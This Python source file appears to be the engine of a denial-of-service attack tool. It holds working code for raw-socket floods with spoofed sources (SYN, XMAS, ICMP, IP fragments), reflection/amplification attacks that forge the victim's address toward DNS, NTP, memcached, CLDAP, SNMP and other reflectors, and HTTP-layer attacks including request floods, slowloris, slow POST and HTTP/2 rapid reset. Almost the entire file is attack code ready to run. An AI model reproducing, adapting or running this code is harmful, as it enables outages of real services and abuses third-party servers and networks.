"""engine.py - packet builders, L4 senders, L7 clients, engine objects.

Nothing here renders. Every engine exposes:
    start() / stop() / toggle_pause() / reset() / snapshot() -> dict
so the dashboard can poll it without knowing which layer is running.
"""

import asyncio
import multiprocessing as mp
import os
import random
import socket
import ssl
import struct
import threading
import time

IS_WIN = os.name == "nt"

# ----------------------------------------------------------------------------- checksums

def csum(data: bytes) -> int:
    """RFC 1071 one's complement sum, odd length zero-padded."""
    if len(data) & 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) | data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def _l4_csum(src: str, dst: str, proto: int, seg: bytes) -> int:
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, proto, len(seg))
    return csum(pseudo + seg)

# ----------------------------------------------------------------------------- builders

# MSS 1460, SACK permitted, timestamps, NOP, window scale 7 -> 20 bytes, offset 10,
# identical in shape to a stock Linux client SYN.
TCP_OPTS = (
    b"\x02\x04\x05\xb4"
    + b"\x04\x02"
    + b"\x08\x0a" + b"\x00" * 8
    + b"\x01"
    + b"\x03\x03\x07"
)

FLAGS = {"syn": 0x02, "ack": 0x10, "rst": 0x04, "fin": 0x01, "psh": 0x18, "xmas": 0x29}


def build_ip(src: str, dst: str, proto: int, payload: bytes,
             ident: int = None, ttl: int = 64, frag: int = 0x4000) -> bytes:
    if ident is None:
        ident = random.getrandbits(16)
    total_len = 20 + len(payload)
    args = [0x45, 0, total_len, ident, frag, ttl, proto, 0,
            socket.inet_aton(src), socket.inet_aton(dst)]
    hdr = struct.pack("!BBHHHBBH4s4s", *args)
    args[7] = csum(hdr)
    return struct.pack("!BBHHHBBH4s4s", *args) + payload


def ip_fragments(src: str, dst: str, proto: int, payload: bytes, mtu: int = 1500):
    """Split into MTU-sized fragments, MF set on all but the last, 8-byte aligned."""
    max_data = (mtu - 20) & ~7
    ident = random.getrandbits(16)
    out = []
    offset = 0
    while offset < len(payload):
        chunk = payload[offset:offset + max_data]
        more = offset + len(chunk) < len(payload)
        frag = (0x2000 if more else 0) | (offset // 8)   # DF stays clear
        out.append(build_ip(src, dst, proto, chunk, ident=ident, frag=frag))
        offset += len(chunk)
    return out


def build_tcp(sport: int, dport: int, seq: int, ack: int, flags: int,
              window: int = 64240, options: bytes = TCP_OPTS) -> bytes:
    off = (20 + len(options)) // 4
    return struct.pack("!HHIIBBHHH", sport, dport, seq, ack, off << 4, flags, window, 0, 0) + options


def tcp_packet(src: str, dst: str, dport: int, flags: int, payload: bytes = b"") -> bytes:
    sport = random.randint(1024, 65535)
    seg = build_tcp(sport, dport, random.getrandbits(32), random.getrandbits(32), flags) + payload
    chk = _l4_csum(src, dst, 6, seg)
    seg = seg[:16] + struct.pack("!H", chk) + seg[18:]
    return build_ip(src, dst, 6, seg)


def build_udp(sport: int, dport: int, payload: bytes) -> bytes:
    return struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload


def icmp_echo(src: str, dst: str, size: int = 64) -> bytes:
    body = os.urandom(max(0, size - 8))
    pkt = struct.pack("!BBHHH", 8, 0, 0, random.getrandbits(16), 1) + body
    chk = csum(pkt)
    pkt = pkt[:2] + struct.pack("!H", chk) + pkt[4:]
    return build_ip(src, dst, 1, pkt)

# ----------------------------------------------------------------------------- amplification

AMP_PORTS = {"dns": 53, "ntp": 123, "memcached": 11211, "ssdp": 1900, "cldap": 389,
             "ripv1": 520, "snmp": 161, "portmap": 111, "netbios": 137,
             "wsdiscovery": 3702, "steam": 27015, "quake3": 27960,
             "chargen": 19, "qotd": 17}


def _ber(tag: int, val: bytes) -> bytes:
    n = len(val)
    if n < 0x80:
        ln = bytes([n])
    else:
        b = n.to_bytes((n.bit_length() + 7) // 8, "big")
        ln = bytes([0x80 | len(b)]) + b
    return bytes([tag]) + ln + val


def _ber_int(v: int) -> bytes:
    if v == 0:
        return _ber(0x02, b"\x00")
    b = v.to_bytes((v.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return _ber(0x02, b)


def encode_qname(name: str) -> bytes:
    out = b""
    for label in name.rstrip(".").split("."):
        if label:
            out += bytes([len(label)]) + label.encode("ascii", "ignore")
    return out + b"\x00"


def amp_payload(kind: str, cfg: dict, rnd=random) -> bytes:
    if kind == "dns":
        return (struct.pack("!HHHHHH", rnd.getrandbits(16), 0x0100, 1, 0, 0, 0)
                + encode_qname(cfg.get("amp_query") or ".")
                + struct.pack("!HH", int(cfg.get("amp_type") or 255), 1))
    if kind == "ntp":
        return b"\x17\x00\x03\x2a" + b"\x00" * 4                  # mode 7, MON_GETLIST_1
    if kind == "memcached":
        return b"stats\r\n"
    if kind == "ssdp":
        return (b"M-SEARCH * HTTP/1.1\r\n"
                b"HOST: 239.255.255.250:1900\r\n"
                b'MAN: "ssdp:discover"\r\n'
                b"MX: 1\r\n"
                b"ST: ssdp:all\r\n\r\n")
    if kind == "cldap":
        return bytes.fromhex(
            "3025020101632004000a01000a0100020100020100010100"
            "870b6f626a656374436c6173733000")
    if kind == "ripv1":
        return b"\x01\x01\x00\x00" + b"\x00" * 16
    if kind == "snmp":
        oid = bytes.fromhex("2b06010201")                        # 1.3.6.1.2.1
        varbind = _ber(0x30, _ber(0x06, oid) + _ber(0x05, b""))
        pdu = _ber(0xA5, _ber_int(rnd.getrandbits(16) or 1) + _ber_int(0)
                   + _ber_int(255) + _ber(0x30, varbind))
        return _ber(0x30, _ber_int(1) + _ber(0x04, b"public") + pdu)
    if kind == "portmap":
        return struct.pack("!9I", rnd.getrandbits(32), 0, 100000, 2, 4, 0, 0, 0, 0)
    if kind == "netbios":
        name = b"\x20CK" + b"A" * 30 + b"\x00"                   # wildcard NBSTAT
        return (struct.pack("!HHHHHH", rnd.getrandbits(16), 0, 1, 0, 0, 0)
                + name + struct.pack("!HH", 0x0021, 0x0001))
    if kind == "wsdiscovery":
        uid = "urn:uuid:%08x-%04x-%04x-%04x-%012x" % (
            rnd.getrandbits(32), rnd.getrandbits(16), rnd.getrandbits(16),
            rnd.getrandbits(16), rnd.getrandbits(48))
        return ('<?xml version="1.0" encoding="utf-8"?>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"'
                ' xmlns:wsa="http://schemas.xmlsoap.org/ws/2004/08/addressing"'
                ' xmlns:wsd="http://schemas.xmlsoap.org/ws/2005/04/discovery">'
                '<soap:Header>'
                '<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>'
                '<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>'
                '<wsa:MessageID>%s</wsa:MessageID>'
                '</soap:Header><soap:Body><wsd:Probe/></soap:Body></soap:Envelope>' % uid
                ).encode()
    if kind == "steam":
        return b"\xff\xff\xff\xffTSource Engine Query\x00"
    if kind == "quake3":
        return b"\xff\xff\xff\xffgetstatus\x0a"
    if kind == "chargen":
        return b"\x00"
    if kind == "qotd":
        return b"\x21"
    raise ValueError(kind)

# ----------------------------------------------------------------------------- spoofing

def spoof_src(cfg, rnd=random) -> str:
    if cfg.get("src"):
        return cfg["src"]
    rng = cfg.get("src_range")
    if rng and "/" in rng:
        base, bits = rng.split("/")
        bits = int(bits)
        ip = struct.unpack("!I", socket.inet_aton(base))[0]
        mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF
        host = rnd.getrandbits(32 - bits) if bits < 32 else 0
        return socket.inet_ntoa(struct.pack("!I", (ip & mask) | host))
    while True:
        a = rnd.randint(1, 223)
        if a in (10, 127, 172, 192):
            continue
        return "%d.%d.%d.%d" % (a, rnd.randint(0, 255), rnd.randint(0, 255), rnd.randint(1, 254))


def load_reflectors(path):
    if not path or not os.path.exists(path):
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(line)
    return out

# ----------------------------------------------------------------------------- L4 worker

def _spin(one, sent, err, pause, batch=128):
    local = 0
    while True:
        for _ in range(batch):
            try:
                one()
                local += 1
            except OSError:
                with err.get_lock():
                    err.value += 1
        with sent.get_lock():
            sent.value += local
        local = 0
        if pause.value:
            while pause.value:
                time.sleep(0.05)


def _raw():
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
    return s


def l4_worker(cfg, sent, err, pause):
    method = cfg["method"]
    dst = cfg["target"]
    dport = cfg["port"]
    rnd = random.Random(os.getpid() ^ int(time.time() * 1000) & 0xFFFF)

    if method in FLAGS:
        sock = _raw()
        flags = FLAGS[method]
        payload = os.urandom(32) if method == "psh" else b""
        _spin(lambda: sock.sendto(
            tcp_packet(spoof_src(cfg, rnd), dst, dport, flags, payload), (dst, 0)),
            sent, err, pause)

    elif method == "tcp":
        def one():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.4)
            try:
                s.connect((dst, dport))
            finally:
                s.close()
        _spin(one, sent, err, pause)

    elif method == "udp":
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
        body = os.urandom(cfg.get("size") or 1200)
        _spin(lambda: sock.sendto(body, (dst, dport)), sent, err, pause)

    elif method == "udprand":
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
        bodies = [os.urandom(rnd.randint(64, 1400)) for _ in range(16)]
        def one():
            sock.sendto(bodies[rnd.randrange(16)], (dst, rnd.randint(1, 65535)))
        _spin(one, sent, err, pause)

    elif method == "icmp":
        sock = _raw()
        size = cfg.get("size") or 64
        _spin(lambda: sock.sendto(icmp_echo(spoof_src(cfg, rnd), dst, size), (dst, 0)),
              sent, err, pause)

    elif method == "frag":
        sock = _raw()
        body = os.urandom(4000)
        def one():
            src = spoof_src(cfg, rnd)
            udp = build_udp(rnd.randint(1024, 65535), dport, body)
            for pkt in ip_fragments(src, dst, 17, udp):
                sock.sendto(pkt, (dst, 0))
        _spin(one, sent, err, pause, batch=32)

    elif method.startswith("amp:"):
        kind = method.split(":", 1)[1]
        payload = amp_payload(kind, cfg)
        port = cfg.get("amp_port") or AMP_PORTS[kind]
        targets = load_reflectors(cfg.get("reflectors"))
        if not targets:
            raise SystemExit("no reflectors loaded - fill %s" % (cfg.get("reflectors") or "reflectors.txt"))
        sock = _raw()
        def one():
            refl = targets[rnd.randrange(len(targets))]
            rport = port
            if ":" in refl:
                refl, tail = refl.rsplit(":", 1)
                try:
                    rport = int(tail)
                except ValueError:
                    pass
            udp = build_udp(rnd.randint(1024, 65535), rport, payload)
            sock.sendto(build_ip(dst, refl, 17, udp), (refl, 0))   # src = victim
        _spin(one, sent, err, pause)

    else:
        raise SystemExit("unknown l4 method " + method)


def check_platform(method):
    if method.startswith("amp:"):
        method = "amp"
    if method in ("syn", "ack", "rst", "fin", "psh", "xmas", "icmp", "frag", "amp"):
        if IS_WIN:
            return ("Windows raw sockets block TCP data and non-local-source UDP "
                    "(MS KB 884487). Run this mode on Linux/WSL2 as root.")
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return "raw sockets need root: sudo python3 ddos.py ..."
    return None


class L4Engine:
    def __init__(self, cfg):
        self.cfg = cfg
        self.sent = mp.Value("L", 0)
        self.err = mp.Value("L", 0)
        self.pause = mp.Value("b", 0)
        self.procs = []
        self.t0 = None

    def start(self):
        self.t0 = time.time()
        self.procs = [mp.Process(target=l4_worker,
                                 args=(self.cfg, self.sent, self.err, self.pause),
                                 daemon=True)
                      for _ in range(self.cfg["workers"])]
        for p in self.procs:
            p.start()

    def toggle_pause(self):
        self.pause.value = 0 if self.pause.value else 1
        return bool(self.pause.value)

    def reset(self):
        with self.sent.get_lock():
            self.sent.value = 0
        with self.err.get_lock():
            self.err.value = 0
        self.t0 = time.time()

    def snapshot(self):
        alive = sum(1 for p in self.procs if p.is_alive())
        return {"sent": self.sent.value, "errors": self.err.value,
                "workers": self.cfg["workers"], "alive": alive,
                "paused": bool(self.pause.value), "elapsed": time.time() - (self.t0 or time.time())}

    def stop(self):
        for p in self.procs:
            p.terminate()
        for p in self.procs:
            p.join(timeout=1)

# ----------------------------------------------------------------------------- L7

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
ACCEPTS = ["text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
           "application/json, text/plain, */*", "*/*"]
LANGS = ["en-US,en;q=0.9", "en-GB,en;q=0.8", "de-DE,de;q=0.9,en;q=0.7", "fr-FR,fr;q=0.9,en;q=0.6"]
VERBS = ["GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH"]
ALNUM = "abcdefghijklmnopqrstuvwxyz0123456789"


def rand_ip(rnd=random):
    while True:
        a = rnd.randint(1, 223)
        if a in (10, 127, 172, 192):
            continue
        return "%d.%d.%d.%d" % (a, rnd.randint(0, 255), rnd.randint(0, 255), rnd.randint(1, 254))


def _word(rnd, lo=4, hi=10):
    return "".join(rnd.choice(ALNUM) for _ in range(rnd.randint(lo, hi)))


def build_request(cfg, rnd=random) -> bytes:
    m = cfg["method"]
    path = cfg["path"]
    if m == "random":
        path = "/" + "/".join(_word(rnd) for _ in range(rnd.randint(1, 3)))
    path += ("&" if "?" in path else "?") + "_=%08x" % rnd.getrandbits(32)

    verb = "POST" if m in ("post", "multipart") else ("PUT" if m == "put" else
                                                      ("HEAD" if m == "head" else "GET"))
    if m == "random":
        verb = rnd.choice(VERBS)

    hdrs = [
        "Host: " + cfg["host_header"],
        "User-Agent: " + rnd.choice(USER_AGENTS),
        "Accept: " + rnd.choice(ACCEPTS),
        "Accept-Language: " + rnd.choice(LANGS),
        "Accept-Encoding: gzip, deflate, br",
        "Connection: keep-alive",
        "Cache-Control: no-cache, no-store, max-age=0",
        "Pragma: no-cache",
        "X-Forwarded-For: " + rand_ip(rnd),
        "X-Real-IP: " + rand_ip(rnd),
        "Referer: %s://%s/" % ("https" if cfg["tls"] else "http", cfg["host_header"]),
    ]
    body = b""

    if m in ("post", "put", "random"):
        body = os.urandom(cfg["post_size"])
        hdrs.append("Content-Type: application/octet-stream")
        hdrs.append("Content-Length: %d" % len(body))
    elif m == "range":
        hdrs.append("Range: bytes=0-%d" % (1 << 30))
    elif m == "cookie":
        jar = "; ".join("%s=%s" % (_word(rnd), "".join(rnd.choice(ALNUM) for _ in range(64)))
                        for _ in range(48))
        hdrs.append("Cookie: " + jar)
    elif m == "multipart":
        boundary = "----" + _word(rnd, 16, 16)
        part = os.urandom(8192)
        body = (("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                 "Content-Type: application/octet-stream\r\n\r\n") % (boundary, _word(rnd), _word(rnd))
                ).encode() + part + ("\r\n--%s--\r\n" % boundary).encode()
        hdrs.append("Content-Type: multipart/form-data; boundary=" + boundary)
        hdrs.append("Content-Length: %d" % len(body))

    rnd.shuffle(hdrs)
    head = ("%s %s HTTP/1.1\r\n" % (verb, path)) + "\r\n".join(hdrs) + "\r\n\r\n"
    return head.encode() + body


def make_ssl(cfg):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers("ECDHE+AESGCM:ECDHE+CHACHA20:DHE+AESGCM:!aNULL:!MD5:!DSS")
    except ssl.SSLError:
        pass
    try:
        ctx.set_alpn_protocols(["h2", "http/1.1"] if cfg["method"] == "h2rapid" else ["http/1.1"])
    except NotImplementedError:
        pass
    return ctx


async def _slow_headers(reader, writer, cfg, rnd):
    writer.write(("GET %s HTTP/1.1\r\nHost: %s\r\n" % (cfg["path"], cfg["host_header"])).encode())
    writer.write(b"User-Agent: " + rnd.choice(USER_AGENTS).encode() + b"\r\n")
    await writer.drain()
    i = 0
    while True:
        await asyncio.sleep(cfg["interval"])
        writer.write(("X-Pad-%d: %s\r\n" % (i, _word(rnd, 4, 32))).encode())
        await writer.drain()
        i += 1


async def _slow_body(reader, writer, cfg, rnd):
    total = 1 << 20
    head = ("POST %s HTTP/1.1\r\nHost: %s\r\nContent-Type: application/octet-stream\r\n"
            "Content-Length: %d\r\n\r\n" % (cfg["path"], cfg["host_header"], total))
    writer.write(head.encode())
    await writer.drain()
    while True:
        await asyncio.sleep(cfg["interval"])
        writer.write(b"x")
        await writer.drain()


async def _h2_rapid(reader, writer, cfg, stats, rnd):
    try:
        import h2.config
        import h2.connection
    except ImportError:
        stats["err"] += 1
        return
    conn = h2.connection.H2Connection(
        config=h2.config.H2Configuration(client_side=True, header_encoding="utf-8"))
    conn.initiate_connection()
    writer.write(conn.data_to_send())
    await writer.drain()
    sid = 1
    for _ in range(cfg["streams"]):
        try:
            conn.send_headers(sid, [
                (":method", "GET"), (":path", cfg["path"]),
                (":scheme", "https"), (":authority", cfg["host_header"]),
                ("user-agent", rnd.choice(USER_AGENTS)),
            ], end_stream=True)
            writer.write(conn.data_to_send())
            conn.reset_stream(sid)
            writer.write(conn.data_to_send())
            await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
            stats["sent"] += 1
            sid += 2
            try:
                data = await asyncio.wait_for(reader.read(65536), timeout=0.001)
                if data:
                    conn.receive_data(data)
            except asyncio.TimeoutError:
                pass
        except Exception:
            break


class L7Engine:
    def __init__(self, cfg):
        self.cfg = cfg
        self.stats = {"sent": 0, "err": 0, "held": 0, "conns": 0}
        self._stop = threading.Event()
        self._paused = False
        self._thread = None
        self.t0 = None

    # -- lifecycle ---------------------------------------------------------
    def start(self):
        self.t0 = time.time()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def _run(self):
        try:
            asyncio.run(self._main())
        except Exception:
            pass

    async def _main(self):
        loop = asyncio.get_running_loop()
        loop.set_exception_handler(self._quiet)
        tasks = [asyncio.create_task(self._client(i)) for i in range(self.cfg["concurrency"])]
        while not self._stop.is_set():
            await asyncio.sleep(0.1)
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

    @staticmethod
    def _quiet(loop, context):
        exc = context.get("exception")
        if isinstance(exc, (ConnectionResetError, ConnectionAbortedError, BrokenPipeError)):
            return
        if "connection_lost" in str(context.get("handle", "")):
            return
        loop.default_exception_handler(context)

    def toggle_pause(self):
        self._paused = not self._paused
        return self._paused

    def reset(self):
        for k in self.stats:
            self.stats[k] = 0
        self.t0 = time.time()

    def snapshot(self):
        return {"sent": self.stats["sent"], "errors": self.stats["err"],
                "held": self.stats["held"], "conns": self.stats["conns"],
                "workers": self.cfg["concurrency"],
                "alive": 0 if self._stop.is_set() else self.cfg["concurrency"],
                "paused": self._paused,
                "elapsed": time.time() - (self.t0 or time.time())}

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=5)

    # -- clients -----------------------------------------------------------
    async def _client(self, idx):
        cfg = self.cfg
        rnd = random.Random(idx ^ int(time.time() * 1000))
        ctx = make_ssl(cfg) if cfg["tls"] else None
        while not self._stop.is_set():
            if self._paused:
                await asyncio.sleep(0.1)
                continue
            writer = None
            try:
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(cfg["host"], cfg["port"], ssl=ctx,
                                            server_hostname=cfg["host"] if ctx else None),
                    timeout=cfg["timeout"])
                self.stats["conns"] += 1
                m = cfg["method"]

                if m == "tls":
                    self.stats["sent"] += 1
                elif m == "slow":
                    self.stats["sent"] += 1
                    self.stats["held"] += 1
                    try:
                        await _slow_headers(reader, writer, cfg, rnd)
                    finally:
                        self.stats["held"] -= 1
                elif m == "slowpost":
                    self.stats["sent"] += 1
                    self.stats["held"] += 1
                    try:
                        await _slow_body(reader, writer, cfg, rnd)
                    finally:
                        self.stats["held"] -= 1
                elif m == "h2rapid":
                    await _h2_rapid(reader, writer, cfg, self.stats, rnd)
                else:
                    for _ in range(cfg["pipeline"]):
                        writer.write(build_request(cfg, rnd))
                        await asyncio.wait_for(writer.drain(), timeout=cfg["timeout"])
                        self.stats["sent"] += 1
                        if cfg["read"]:
                            try:
                                await asyncio.wait_for(reader.read(cfg["read"]),
                                                       timeout=cfg["timeout"])
                            except asyncio.TimeoutError:
                                pass
            except (asyncio.TimeoutError, OSError, ssl.SSLError):
                self.stats["err"] += 1
            except asyncio.CancelledError:
                raise
            finally:
                self.stats["conns"] = max(0, self.stats["conns"] - 1)
                if writer is not None:
                    try:
                        writer.transport.abort()
                    except Exception:
                        pass
